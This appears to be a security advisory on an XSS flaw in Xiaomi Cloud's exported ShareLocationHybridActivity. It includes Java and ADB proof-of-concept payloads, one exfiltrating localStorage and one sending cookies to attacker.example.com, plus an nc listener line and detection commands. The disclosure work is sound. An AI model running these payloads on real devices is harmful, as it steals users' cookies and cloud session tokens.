# MD02: Xiaomi Cloud -- XSS via WebView Broadcast `[MEDIUM]`

| Property   | Value                                                        |
|------------|--------------------------------------------------------------|
| Severity   | MEDIUM                                                       |
| CWE        | CWE-79 (Improper Neutralization of Input During Web Page Generation) |
| Package    | com.miui.cloudservice                                        |
| Component  | com.miui.cloudservice.hybrid.ShareLocationHybridActivity     |
| Verified   | 2026-07-21 (Redmi Note 11, spesn, Android 11 / SDK 30)       |

## Description

`ShareLocationHybridActivity` in `com.miui.cloudservice` exports an intent filter for
`ACTION_DATA_CHANGED`. When this broadcast is received, the activity extracts a `push_data`
extra from the intent and concatenates it directly into a JavaScript string that is then
evaluated (`eval()`) inside a WebView context.

No sanitization is applied to `push_data` before interpolation into the JavaScript code.
A malicious app can send a crafted broadcast containing JavaScript payload in `push_data`,
which executes in the origin of the Xiaomi Cloud WebView. This grants the attacker access
to WebView-local storage, cookies, and potentially cloud session tokens.

## Impact

Cross-site scripting in the Xiaomi Cloud WebView enables:
- Reading WebView local storage and cookies, which may contain cloud session tokens.
- Executing arbitrary JavaScript in the `com.miui.cloudservice` origin context.
- Potential access to synchronized cloud data through the authenticated WebView session.
- The attack requires sending a single broadcast -- no user interaction needed.

## PoC (Java)

```java
public class CloudXssPoc {
    // AndroidManifest.xml requires no special permissions

    public static void triggerXss(Context context) {
        Intent intent = new Intent();
        intent.setComponent(new ComponentName(
            "com.miui.cloudservice",
            "com.miui.cloudservice.hybrid.ShareLocationHybridActivity"
        ));
        intent.setAction("ACTION_DATA_CHANGED");

        String payload = "');alert(document.cookie);//";
        intent.putExtra("push_data", payload);

        // Start the activity via broadcast
        context.startActivity(intent);
    }

    // More impactful payload: exfiltrate localStorage
    public static void triggerExfil(Context context, String callbackUrl) {
        Intent intent = new Intent();
        intent.setComponent(new ComponentName(
            "com.miui.cloudservice",
            "com.miui.cloudservice.hybrid.ShareLocationHybridActivity"
        ));
        intent.setAction("ACTION_DATA_CHANGED");

        String payload = "');"
            + "var x=new XMLHttpRequest();"
            + "x.open('GET','" + callbackUrl + "?d='+btoa(JSON.stringify(localStorage)),false);"
            + "x.send();//";

        intent.putExtra("push_data", payload);
        context.startActivity(intent);
    }
}
```

## PoC (ADB)

```bash
# Start the vulnerable activity with a simple alert payload
adb shell am start -n com.miui.cloudservice/com.miui.cloudservice.hybrid.ShareLocationHybridActivity \
    -a ACTION_DATA_CHANGED \
    --es push_data "');alert('XSS_POC');//"

# OOB exfiltration payload (replace callback URL)
adb shell am start -n com.miui.cloudservice/com.miui.cloudservice.hybrid.ShareLocationHybridActivity \
    -a ACTION_DATA_CHANGED \
    --es push_data "');new Image().src='https://attacker.example.com/log?c='+document.cookie;//"

# Monitor for reflected data on attacker server
# (run on attacker's server)
# nc -lvp 8080
```

## Detection

```bash
# Verify the activity is exported and has an intent filter for ACTION_DATA_CHANGED
adb shell dumpsys package com.miui.cloudservice | grep -A20 "ShareLocationHybridActivity"

# Check for intent-filter declarations
adb shell dumpsys package com.miui.cloudservice | grep -A5 "ACTION_DATA_CHANGED"

# Monitor WebView load events for JS injection indicators
adb logcat | grep -E "ShareLocation|chrome|WebView"

# Check if JavaScript is enabled in the WebView (via dumpsys)
adb shell dumpsys webviewupdate
```

## Affected Versions

| Version                | Affected |
|------------------------|----------|
| com.miui.cloudservice (MIUI 13) | Yes |
| MIUI 13.0.7.0          | Yes      |
| MIUI 14 (unverified)   | Unknown  |

## Reference

- CWE-79: https://cwe.mitre.org/data/definitions/79.html
